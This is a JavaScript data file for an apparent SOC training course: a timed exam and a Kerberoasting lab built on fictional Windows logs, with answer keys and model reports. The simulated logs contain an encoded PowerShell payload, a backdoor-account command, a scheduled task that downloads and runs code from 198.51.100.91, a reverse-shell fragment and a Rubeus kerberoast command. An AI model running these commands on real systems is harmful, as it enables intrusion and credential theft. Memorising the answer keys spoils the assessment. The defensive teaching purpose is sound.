/* Course 3 — timed assessment (exam-c3) and practice lab win-02. All data is fictional; external addresses are from documentation ranges. */
window.SOC = window.SOC || {};
(function (S) {
  S.exams = S.exams || {};
  S.exams.c3 = { kind: "lab", lab: "exam-c3", mins: 60,
    intro: "Sixty minutes with an unfamiliar set of exported Windows logs from server CV-APP03. Answer four questions — <b>was there a successful compromise, which account, by what method, and what persisted</b> — then <b>write the PowerShell (Get-WinEvent) query that proves one of your answers</b>. Pass requires both halves: all four answers correct with the supporting events pinned, and a query that would actually return the proof. Nothing is revealed until you submit." };

  const ENC = "bgBlAHQAIAB1AHMAZQByACAAcwB1AHAAcAAwAHIAdAAgACcAUwBwAHIAMQBuAGcAIQAyADAAMgA2ACcAIAAvAGEAZABkADsAIABuAGUAdAAgAGwAbwBjAGEAbABnAHIAbwB1AHAAIABhAGQAbQBpAG4AaQBzAHQAcgBhAHQAbwByAHMAIABzAHUAcABwADAAcgB0ACAALwBhAGQAZAA7ACAAcwBjAGgAdABhAHMAawBzACAALwBjAHIAZQBhAHQAZQAgAC8AdABuACAAJwBcAE0AaQBjAHIAbwBzAG8AZgB0AFwAVwBpAG4AZABvAHcAcwBcAE0AYQBpAG4AdABlAG4AYQBuAGMAZQBcAFMAeQBzAEMAaABlAGMAawAnACAALwB0AHIAIAAnAHAAbwB3AGUAcgBzAGgAZQBsAGwAIAAtAG4AbwBwACAALQB3ACAAaABpAGQAZABlAG4AIAAtAGMAIABpAGUAeAAoAGkAdwByACAAaAB0AHQAcAA6AC8ALwAxADkAOAAuADUAMQAuADEAMAAwAC4AOQAxAC8AYwAuAHAAcwAxACAALQBVAHMAZQBCAGEAcwBpAGMAUABhAHIAcwBpAG4AZwApACcAIAAvAHMAYwAgAG8AbgBsAG8AZwBvAG4AIAAvAHIAdQAgAFMAWQBTAFQARQBNACAALwBmAA==";

  // 4625 burst against svc_scan from 10.20.6.40
  const fails = [];
  for (let i = 0; i < 16; i++) { const s = i * 18; const t = `01:${String(47 + Math.floor(s / 60)).padStart(2, "0")}:${String(s % 60).padStart(2, "0")}`; fails.push(`2026-11-28 ${t}  4625  TargetUserName=svc_scan  LogonType=3  IpAddress=10.20.6.40  WorkstationName=CV-LAB-PC07  AuthenticationPackageName=NTLM  Status=0xC000006D  SubStatus=0xC000006A`); }

  S.labs.push({ id: "exam-c3", area: "win", exam: true, examFor: "c3", title: "C3 assessment: unfamiliar server CV-APP03", mins: 60,
    brief: `<p><b>Situation</b> · The SIEM raised <code>New service installed on server</code> for <b>CV-APP03</b> (application server, 10.20.0.43) at 01:53 UTC on 28 Nov 2026. You have the server's exported Security, System, Sysmon, PowerShell and Task Scheduler logs for 28 Nov.</p>
<p><b>Context</b> · 10.20.6.40 is <b>CV-LAB-PC07</b>, a shared training-room PC. <code>svc_scan</code> is a vulnerability-scanner service account; it is a local administrator on servers and is only expected to log on from the scanner <b>CV-VSCAN01 (10.20.0.60)</b> on Sundays. <code>j.berg</code> is a server administrator. SCCM and Google Chrome are deployed by IT.</p>
<p>Answer the four questions, cite the events (click lines to pin them), decide, write it up, and write the query.</p>`,
    artifacts: [
      { n: "Security.evtx (exported)", lines: [
        "2026-11-28 00:10:02  4624  TargetUserName=CV-APP03$  LogonType=5  LogonProcessName=Advapi  AuthenticationPackageName=Negotiate",
        "2026-11-28 01:12:44  4625  TargetUserName=administrator  LogonType=3  IpAddress=10.20.6.40  WorkstationName=CV-LAB-PC07  SubStatus=0xC000006A",
        "2026-11-28 01:12:47  4625  TargetUserName=admin  LogonType=3  IpAddress=10.20.6.40  WorkstationName=CV-LAB-PC07  SubStatus=0xC0000064",
        "2026-11-28 01:12:50  4625  TargetUserName=backup  LogonType=3  IpAddress=10.20.6.40  WorkstationName=CV-LAB-PC07  SubStatus=0xC0000064",
        ...fails,
        "2026-11-28 01:52:55  4624  TargetUserName=svc_scan  LogonType=3  IpAddress=10.20.6.40  WorkstationName=CV-LAB-PC07  LogonProcessName=NtLmSsp  AuthenticationPackageName=NTLM  TargetLogonId=0x8F3A21",
        "2026-11-28 01:52:55  4672  SubjectUserName=svc_scan  SubjectLogonId=0x8F3A21  Privileges=SeDebugPrivilege SeBackupPrivilege SeImpersonatePrivilege …",
        "2026-11-28 01:53:03  4720  SubjectUserName=CV-APP03$  TargetUserName=supp0rt  (A user account was created)",
        "2026-11-28 01:53:03  4732  SubjectUserName=CV-APP03$  MemberSid=S-1-5-21-…-1012 (supp0rt)  TargetUserName=Administrators",
        "2026-11-28 01:53:04  4698  SubjectUserName=CV-APP03$  TaskName=\\Microsoft\\Windows\\Maintenance\\SysCheck",
        "2026-11-28 01:53:40  4634  TargetUserName=svc_scan  TargetLogonId=0x8F3A21  LogonType=3",
        "2026-11-28 07:15:22  4698  SubjectUserName=svc_sccm  TaskName=\\Microsoft\\Configuration Manager\\Configuration Manager Health Evaluation",
        "2026-11-28 08:29:51  4625  TargetUserName=j.berg  LogonType=10  IpAddress=10.20.1.22  WorkstationName=CV-ADM01  SubStatus=0xC000006A",
        "2026-11-28 08:30:02  4624  TargetUserName=j.berg  LogonType=10  IpAddress=10.20.1.22  WorkstationName=CV-ADM01  AuthenticationPackageName=Kerberos  TargetLogonId=0x9A0C77",
        "2026-11-28 08:30:02  4672  SubjectUserName=j.berg  SubjectLogonId=0x9A0C77"] },
      { n: "System.evtx (exported)", lines: [
        "2026-11-28 01:53:01  7045  ServiceName=WinUpdateHelper  ServiceFileName=%COMSPEC% /c powershell.exe -nop -w hidden -enc " + ENC + "  ServiceType=user mode service  StartType=demand start  AccountName=LocalSystem",
        "2026-11-28 01:53:01  7036  The WinUpdateHelper service entered the running state.",
        "2026-11-28 01:53:06  7009  A timeout was reached (30000 milliseconds) while waiting for the WinUpdateHelper service to connect.",
        "2026-11-28 07:14:58  7045  ServiceName=Google Chrome Elevation Service (GoogleChromeElevationService)  ServiceFileName=\"C:\\Program Files\\Google\\Chrome\\Application\\131.0.6778.86\\elevation_service.exe\"  StartType=demand start  AccountName=LocalSystem",
        "2026-11-28 07:14:58  7036  The Windows Update service entered the running state."] },
      { n: "Sysmon/Operational (exported)", lines: [
        "2026-11-28 01:53:01  1  Image=C:\\Windows\\System32\\cmd.exe  ParentImage=C:\\Windows\\System32\\services.exe  User=NT AUTHORITY\\SYSTEM  CommandLine=C:\\Windows\\system32\\cmd.exe /c powershell.exe -nop -w hidden -enc bgBlAHQAIAB1AHMAZQByACAAcwB1AHAAcAAwAHIAdAAg…",
        "2026-11-28 01:53:02  1  Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe  ParentImage=C:\\Windows\\System32\\cmd.exe  User=NT AUTHORITY\\SYSTEM  CommandLine=powershell.exe -nop -w hidden -enc bgBlAHQAIAB1AHMAZQByACAAcwB1AHAAcAAwAHIAdAAg…",
        "2026-11-28 01:53:03  1  Image=C:\\Windows\\System32\\net.exe  ParentImage=…\\powershell.exe  User=NT AUTHORITY\\SYSTEM  CommandLine=\"C:\\Windows\\system32\\net.exe\" user supp0rt Spr1ng!2026 /add",
        "2026-11-28 01:53:03  1  Image=C:\\Windows\\System32\\net.exe  ParentImage=…\\powershell.exe  User=NT AUTHORITY\\SYSTEM  CommandLine=\"C:\\Windows\\system32\\net.exe\" localgroup administrators supp0rt /add",
        "2026-11-28 01:53:04  1  Image=C:\\Windows\\System32\\schtasks.exe  ParentImage=…\\powershell.exe  User=NT AUTHORITY\\SYSTEM  CommandLine=\"C:\\Windows\\system32\\schtasks.exe\" /create /tn \\Microsoft\\Windows\\Maintenance\\SysCheck /tr \"powershell -nop -w hidden -c iex(iwr http://198.51.100.91/c.ps1 -UseBasicParsing)\" /sc onlogon /ru SYSTEM /f",
        "2026-11-28 07:14:57  1  Image=C:\\Windows\\ccmcache\\4\\ChromeSetup.exe  ParentImage=C:\\Windows\\CCM\\CcmExec.exe  User=NT AUTHORITY\\SYSTEM",
        "2026-11-28 08:30:09  1  Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe  ParentImage=C:\\Windows\\System32\\svchost.exe  User=NT AUTHORITY\\SYSTEM  CommandLine=powershell -nop -w hidden -c iex(iwr http://198.51.100.91/c.ps1 -UseBasicParsing)",
        "2026-11-28 08:30:09  22  Image=…\\powershell.exe  QueryName=198.51.100.91  (IP literal — no DNS lookup needed)",
        "2026-11-28 08:30:10  3  Image=…\\powershell.exe  User=NT AUTHORITY\\SYSTEM  DestinationIp=198.51.100.91  DestinationPort=80  Initiated=true"] },
      { n: "PowerShell/Operational (exported)", lines: [
        "2026-11-28 01:53:02  4104  Level=Warning  ScriptBlockText=net user supp0rt 'Spr1ng!2026' /add; net localgroup administrators supp0rt /add; schtasks /create /tn '\\Microsoft\\Windows\\Maintenance\\SysCheck' /tr 'powershell -nop -w hidden -c iex(iwr http://198.51.100.91/c.ps1 -UseBasicParsing)' /sc onlogon /ru SYSTEM /f",
        "2026-11-28 08:30:10  4104  Level=Warning  ScriptBlockText=iex(iwr http://198.51.100.91/c.ps1 -UseBasicParsing)",
        "2026-11-28 08:30:11  4104  Level=Warning  ScriptBlockText=$s=New-Object Net.Sockets.TCPClient('198.51.100.91',443);$st=$s.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$st.Read($b,0,$b.Length)) -ne 0){ … }  (MessageNumber 1 of 1)"] },
      { n: "TaskScheduler/Operational (exported)", lines: [
        "2026-11-28 01:53:04  106  User \"NT AUTHORITY\\SYSTEM\" registered Task Scheduler task \"\\Microsoft\\Windows\\Maintenance\\SysCheck\"",
        "2026-11-28 07:15:22  106  User \"CORVID\\svc_sccm\" registered Task Scheduler task \"\\Microsoft\\Configuration Manager\\Configuration Manager Health Evaluation\"",
        "2026-11-28 08:30:09  200  Task Scheduler launched action \"powershell\" in instance … of task \"\\Microsoft\\Windows\\Maintenance\\SysCheck\" (trigger: logon of CORVID\\j.berg)"] }],
    qs: [
      { id: "comp", q: "Was there a successful compromise of CV-APP03?", type: "mcq", o: ["No — only failed logons; everything else is IT activity", "Yes — a password brute force over the network succeeded and the attacker executed commands as SYSTEM", "Yes — j.berg's RDP logon at 08:30 was the attacker", "Cannot be determined from these logs"], a: 1, why: "16 failures then a 4624 for the same account from the same source, followed within seconds by a service install running encoded PowerShell, a new admin account and a scheduled task. j.berg's 08:30 logon is an expected admin from the admin jump host — it is what triggered the task, not the intrusion." },
      { id: "acct", q: "Which account was compromised to get in?", type: "mcq", o: ["administrator", "j.berg", "svc_scan", "supp0rt"], a: 2, why: "svc_scan — 4625 ×16 with 0xC000006A (account exists, wrong password), then 4624 type 3 from 10.20.6.40 with 4672 (it is a local admin). supp0rt is the account the attacker <i>created</i> afterwards." },
      { id: "method", q: "By what method?", type: "mcq", o: ["RDP brute force followed by an interactive session", "Network (SMB/NTLM) password brute force of svc_scan from CV-LAB-PC07, then remote service creation (7045) to run an encoded PowerShell command as SYSTEM", "Phishing email with a macro", "Kerberoasting of svc_scan"], a: 1, why: "Type 3 NTLM logons (not type 10) from CV-LAB-PC07, then a service whose 'binary' is cmd → powershell -enc: the PsExec/smbexec-style remote execution pattern. There is no email or Kerberos evidence." },
      { id: "persist", q: "What persisted? (select all)", type: "multi", o: ["Google Chrome Elevation Service", "Scheduled task \\Microsoft\\Windows\\Maintenance\\SysCheck running PowerShell from 198.51.100.91 at every logon as SYSTEM", "Configuration Manager Health Evaluation task", "New local administrator account supp0rt", "WinUpdateHelper service"], a: [1, 3], why: "Two persistence mechanisms: the SysCheck task (it fired at j.berg's 08:30 logon and opened a reverse shell to 198.51.100.91:443) and the supp0rt local admin. WinUpdateHelper was a one-shot execution vehicle (demand start, timed out at 01:53:06) — a strong answer still lists it for removal. Chrome and SCCM entries are IT deployments (CcmExec parent, svc_sccm)." },
      { id: "query", q: "Write the PowerShell query (Get-WinEvent) that proves one of your answers from the exported files, e.g. the svc_scan success, the service install, the task creation or the account creation.", type: "code",
        checks: [["get-winevent", "uses Get-WinEvent"], ["-path|path\\s*=|\\.evtx", "reads the exported .evtx file"], ["4624|7045|4698|4720|4732|\\b106\\b|4104", "filters on an event ID that proves the answer"], ["filterhashtable|filterxpath|where-object|\\?\\s*\\{", "filters the events (hashtable, XPath or Where-Object)"], ["svc_scan|winupdatehelper|syscheck|supp0rt|10\\.20\\.6\\.40|targetusername|servicename|taskname", "narrows to the specific evidence"]],
        model: "Get-WinEvent -Path .\\Security.evtx -FilterXPath \"*[System[EventID=4624] and EventData[Data[@Name='TargetUserName']='svc_scan']]\"", why: "Any query that reads the exported file, filters on the right event ID and narrows to the account, service, task or source address proves the answer. Hashtable alternative: <code>Get-WinEvent -FilterHashtable @{Path='.\\System.evtx'; Id=7045} | ? Message -match 'WinUpdateHelper'</code>." }],
    groups: [{ n: "Compromise", q: "comp", k: "logon" }, { n: "Account", q: "acct", k: "logon" }, { n: "Method", q: "method", k: "method" }, { n: "Persistence", q: "persist", k: "persist" }, { n: "PowerShell query", q: "query", k: null }],
    key: [
      { g: "logon", a: "Security.evtx (exported)", m: "4624\\s+TargetUserName=svc_scan", why: "The successful network logon as svc_scan from 10.20.6.40" },
      { g: "method", a: "Security.evtx (exported)", m: "4625\\s+TargetUserName=svc_scan", why: "The brute-force failures against svc_scan" },
      { g: "method", a: "System.evtx (exported)", m: "WinUpdateHelper.*-enc", why: "The 7045 remote service running encoded PowerShell" },
      { g: "method", a: "Sysmon/Operational (exported)", m: "ParentImage=C:\\\\Windows\\\\System32\\\\services\\.exe", why: "services.exe → cmd → PowerShell: execution via the service" },
      { g: "persist", a: "Security.evtx (exported)", m: "4698\\s+SubjectUserName=CV-APP03\\$", why: "Task SysCheck created" },
      { g: "persist", a: "Security.evtx (exported)", m: "4720|4732", why: "supp0rt created and added to Administrators" },
      { g: "persist", a: "Sysmon/Operational (exported)", m: "schtasks\\.exe.*SysCheck|net\\.exe.*supp0rt", why: "The commands that created the persistence" },
      { g: "persist", a: "TaskScheduler/Operational (exported)", m: "200\\s+Task Scheduler launched.*SysCheck", why: "The task firing at 08:30" }],
    verdict: "tp", sev: "critical", esc: true,
    iocs: { good: ["10.20.6.40", "198.51.100.91", "http://198.51.100.91/c.ps1", "supp0rt", "SysCheck", "WinUpdateHelper"], bad: ["10.20.1.22", "10.20.0.60", "GoogleChromeElevationService"] },
    ents: ["svc_scan", "CV-APP03", "10.20.6.40", "supp0rt", "SysCheck"],
    model: `<p><b>Summary.</b> CV-APP03 was compromised on 28 Nov 2026. From <b>10.20.6.40 (CV-LAB-PC07)</b>, an attacker brute-forced the local-admin service account <b>svc_scan</b> over SMB/NTLM (16 × 4625 0xC000006A, 01:47:00–01:51:30 — after probing administrator/admin/backup at 01:12) and logged on at <b>01:52:55</b> (4624 type 3, NTLM, 4672). At 01:53:01 they installed service <b>WinUpdateHelper</b> (7045) whose command was <code>cmd /c powershell -nop -w hidden -enc …</code>; decoded (and visible in 4104) it created local admin <b>supp0rt</b> (4720, 4732) and scheduled task <b>\\Microsoft\\Windows\\Maintenance\\SysCheck</b> (4698, 106) that runs <code>iex(iwr http://198.51.100.91/c.ps1)</code> as SYSTEM at every logon.</p>
<p><b>Impact.</b> At 08:30, j.berg's legitimate RDP logon (from jump host CV-ADM01) triggered the task (TaskScheduler 200); PowerShell connected to 198.51.100.91 and the 4104 shows a <b>reverse shell</b> to 198.51.100.91:443 running as SYSTEM. The server is under active remote control.</p>
<p><b>Verdict:</b> true positive, <b>critical</b>. <b>Escalated</b> immediately as a major incident. Recommend: isolate CV-APP03; investigate CV-LAB-PC07; reset svc_scan (and restrict it to CV-VSCAN01, remove local admin where not needed); remove supp0rt, SysCheck and WinUpdateHelper after evidence capture; block 198.51.100.91; sweep all servers for svc_scan logons from 10.20.6.40 and for the SysCheck task. Not malicious: the Chrome elevation service and SCCM health task (IT deployments) and j.berg's logon.</p>
<p><b>IOCs:</b> 10.20.6.40 (internal source), 198.51.100.91, http://198.51.100.91/c.ps1, account supp0rt, task SysCheck, service WinUpdateHelper.</p>
<p><b>Query:</b> <code>Get-WinEvent -Path .\\Security.evtx -FilterXPath "*[System[EventID=4624] and EventData[Data[@Name='TargetUserName']='svc_scan']]"</code></p>`,
    pitfalls: "Blaming j.berg because the task fired at their logon; treating the Chrome/SCCM entries as malicious; naming supp0rt as the way in (it was created afterwards); calling it RDP because it is a server; missing that the task actually executed and opened a shell — which makes it critical, not high." });

  // ---------------- Practice: Kerberoasting
  const tgs = [];
  const spns = ["MSSQLSvc/sql01.corvid.local:1433|svc_sql", "HTTP/intranet.corvid.local|svc_web", "MSSQLSvc/sql02.corvid.local:1433|svc_sql2", "HTTP/reports.corvid.local|svc_ssrs", "FIMService/fim01.corvid.local|svc_fim", "exchangeAB/ex01.corvid.local|svc_exch", "HTTP/sharepoint.corvid.local|svc_sp", "CIFS/backup01.corvid.local|svc_backup", "MSSQLSvc/hr-db.corvid.local:1433|svc_hrsql", "HTTP/jira.corvid.local|svc_jira", "ldap/app05.corvid.local|svc_app05", "HTTP/crm.corvid.local|svc_crm", "MSSQLSvc/bi01.corvid.local:1433|svc_bi", "WSMAN/mgmt02.corvid.local|svc_mgmt"];
  spns.forEach((x, i) => { const [spn, acct] = x.split("|"); tgs.push(`2026-12-02 14:21:${String(10 + i * 3).padStart(2, "0")}  4769  TargetUserName=m.okoro@CORVID.LOCAL  ServiceName=${acct}  (SPN ${spn})  TicketEncryptionType=0x17  IpAddress=::ffff:10.20.4.66  Status=0x0`); });
  S.labs.push({ id: "win-02", area: "win", title: "Unusual service-ticket burst on a domain controller", after: "c3", mins: 35,
    brief: `<p><b>Alert</b> · <code>Multiple Kerberos service tickets with RC4 encryption</code> · DC <b>CV-DC01</b> · user <b>m.okoro</b> · 2 Dec 2026 14:21 UTC.</p><p><b>Context</b> · m.okoro is a mechanical engineer on workstation <b>CV-ENG-WS03 (10.20.4.66)</b>. The domain was moved to AES Kerberos in 2025; RC4 should be rare. You have the DC's 4769 events for the hour and an EDR process export from CV-ENG-WS03.</p>`,
    artifacts: [
      { n: "DC01 Security 4769 (14:00–15:00)", lines: [
        "2026-12-02 14:02:11  4769  TargetUserName=m.okoro@CORVID.LOCAL  ServiceName=CV-FS01$  TicketEncryptionType=0x12  IpAddress=::ffff:10.20.4.66  Status=0x0",
        "2026-12-02 14:05:40  4769  TargetUserName=svc_monitor@CORVID.LOCAL  ServiceName=CV-APP03$  TicketEncryptionType=0x12  IpAddress=::ffff:10.20.0.15  Status=0x0",
        "2026-12-02 14:09:03  4769  TargetUserName=l.ferreira@CORVID.LOCAL  ServiceName=svc_jira  TicketEncryptionType=0x12  IpAddress=::ffff:10.20.4.71  Status=0x0",
        ...tgs,
        "2026-12-02 14:33:57  4769  TargetUserName=m.okoro@CORVID.LOCAL  ServiceName=CV-FS01$  TicketEncryptionType=0x12  IpAddress=::ffff:10.20.4.66  Status=0x0",
        "2026-12-02 14:40:12  4769  TargetUserName=svc_backup@CORVID.LOCAL  ServiceName=CV-BKP01$  TicketEncryptionType=0x17  IpAddress=::ffff:10.20.0.21  Status=0x0"] },
      { n: "EDR process export CV-ENG-WS03", lines: [
        "2026-12-02 14:18:02  explorer.exe → chrome.exe  user=CORVID\\m.okoro",
        "2026-12-02 14:19:44  chrome.exe wrote C:\\Users\\m.okoro\\Downloads\\cad_tools.zip",
        "2026-12-02 14:20:31  explorer.exe → C:\\Users\\m.okoro\\Downloads\\cad_tools\\rb.exe  OriginalFileName=Rubeus.exe  SHA256=7d4b1f0c9a2e…e91c (unsigned)",
        "2026-12-02 14:21:05  rb.exe  CommandLine=rb.exe kerberoast /rc4opsec /outfile:C:\\Users\\m.okoro\\AppData\\Local\\Temp\\h.txt",
        "2026-12-02 14:21:55  rb.exe wrote C:\\Users\\m.okoro\\AppData\\Local\\Temp\\h.txt (61 KB)",
        "2026-12-02 14:24:18  powershell.exe  CommandLine=Compress-Archive $env:TEMP\\h.txt $env:TEMP\\cad.zip",
        "2026-12-02 14:25:02  chrome.exe network 203.0.113.140:443  host=paste-drop.example  bytes_out=63,880"] },
      { n: "Asset and service notes", lines: [
        "svc_backup: legacy NAS integration, RC4 exception approved (CHG-1987) — 0x17 expected from CV-BKP01 only",
        "svc_monitor: monitoring account, polls CV-APP03 every 30 min",
        "m.okoro: no admin rights; no role that needs SQL, Exchange or FIM service tickets"] }],
    qs: [
      { id: "q1", q: "What does the 14:21 activity from m.okoro's session represent?", type: "mcq", o: ["Normal Kerberos use while opening applications", "Kerberoasting: service tickets requested for 14 SPN accounts with RC4 so they can be cracked offline", "A DCSync attack", "A password spray"], a: 1, why: "14 different service accounts in 40 seconds, RC4 forced on an AES domain, from a user with no business need — Kerberoasting. The EDR export confirms Rubeus kerberoast." },
      { id: "q2", q: "Which RC4 ticket in the window is expected and should NOT be part of the incident?", type: "mcq", o: ["m.okoro → svc_jira", "svc_backup → CV-BKP01$ at 14:40", "m.okoro → svc_sql", "None — all RC4 is malicious"], a: 1, why: "svc_backup has an approved RC4 exception (CHG-1987) from CV-BKP01 — documented and expected." },
      { id: "q3", q: "What happened to the ticket hashes after they were requested?", type: "mcq", o: ["Nothing — they stayed in memory", "Written to h.txt, compressed to cad.zip and very likely uploaded to paste-drop.example (203.0.113.140)", "Sent to the DC", "Deleted by Defender"], a: 1, why: "rb.exe wrote h.txt; PowerShell zipped it; Chrome sent ~64 KB to 203.0.113.140 a minute later — the hashes have probably left the network, so cracking can happen offline at the attacker's leisure." },
      { id: "q4", q: "Which user account or workstation name ran the tool?", type: "text", accept: ["m\\.?okoro", "eng-ws03"], why: "m.okoro's session on CV-ENG-WS03 — whether by m.okoro or by malware/an attacker in that session is for Tier 2 to establish." }],
    key: [
      { a: "DC01 Security 4769 (14:00–15:00)", m: "14:21:.*TicketEncryptionType=0x17.*10\\.20\\.4\\.66", why: "The RC4 service-ticket burst from 10.20.4.66" },
      { a: "EDR process export CV-ENG-WS03", m: "kerberoast", why: "Rubeus kerberoast command line" },
      { a: "EDR process export CV-ENG-WS03", m: "OriginalFileName=Rubeus", why: "rb.exe is Rubeus renamed" },
      { a: "EDR process export CV-ENG-WS03", m: "paste-drop|203\\.0\\.113\\.140", why: "Likely upload of the hashes" }],
    verdict: "tp", sev: "high", esc: true,
    actions: { o: ["Escalate to Tier 2 as credential-access activity with likely exfiltration of service-ticket hashes", "Recommend the 14 targeted service accounts' passwords are rotated to long random values and RC4 disabled for them", "Isolate CV-ENG-WS03 via EDR (workstation; playbook allows)", "Request a block of 203.0.113.140 / paste-drop.example", "Reset the krbtgt account yourself", "Close — the tickets were issued successfully, so nothing failed", "Include svc_backup's 14:40 RC4 ticket in the incident and disable svc_backup"], req: [0, 1, 2, 3], bad: [4, 5, 6] },
    iocs: { good: ["rb.exe", "203.0.113.140", "paste-drop.example", "h.txt", "cad_tools.zip"], bad: ["10.20.0.21", "svc_backup", "10.20.0.15"] },
    ents: ["m.okoro", "10.20.4.66", "CV-ENG-WS03", "Rubeus"],
    model: `<p><b>Summary.</b> At 14:21:10–14:21:49 on 2 Dec, m.okoro's session on <b>CV-ENG-WS03 (10.20.4.66)</b> requested service tickets for <b>14 SPN accounts</b> with <b>RC4 (0x17)</b> — Kerberoasting. EDR shows <code>rb.exe</code> (OriginalFileName <b>Rubeus.exe</b>, from <code>cad_tools.zip</code> downloaded at 14:19) running <code>kerberoast /rc4opsec /outfile:…\\h.txt</code>; the output was zipped and ~64 KB sent to <b>paste-drop.example (203.0.113.140)</b> at 14:25.</p>
<p><b>Verdict:</b> true positive — credential access with likely exfiltration; <b>high</b> (no evidence yet the hashes were cracked or used). <b>Escalated</b> to Tier 2. Recommended: isolate CV-ENG-WS03; block 203.0.113.140/paste-drop.example; rotate the 14 service-account passwords to long random values and remove RC4 for them (Tier 2/AD team); establish whether m.okoro ran it knowingly; watch for logons by those service accounts from unusual hosts. Not part of the incident: svc_backup's RC4 ticket (approved exception CHG-1987).</p>`,
    pitfalls: "Closing because every ticket request 'succeeded'; resetting krbtgt (that is for golden tickets, and not an L1 action); sweeping svc_backup's approved exception into the incident; missing the exfiltration — which is what makes rotation urgent." });
})(window.SOC);
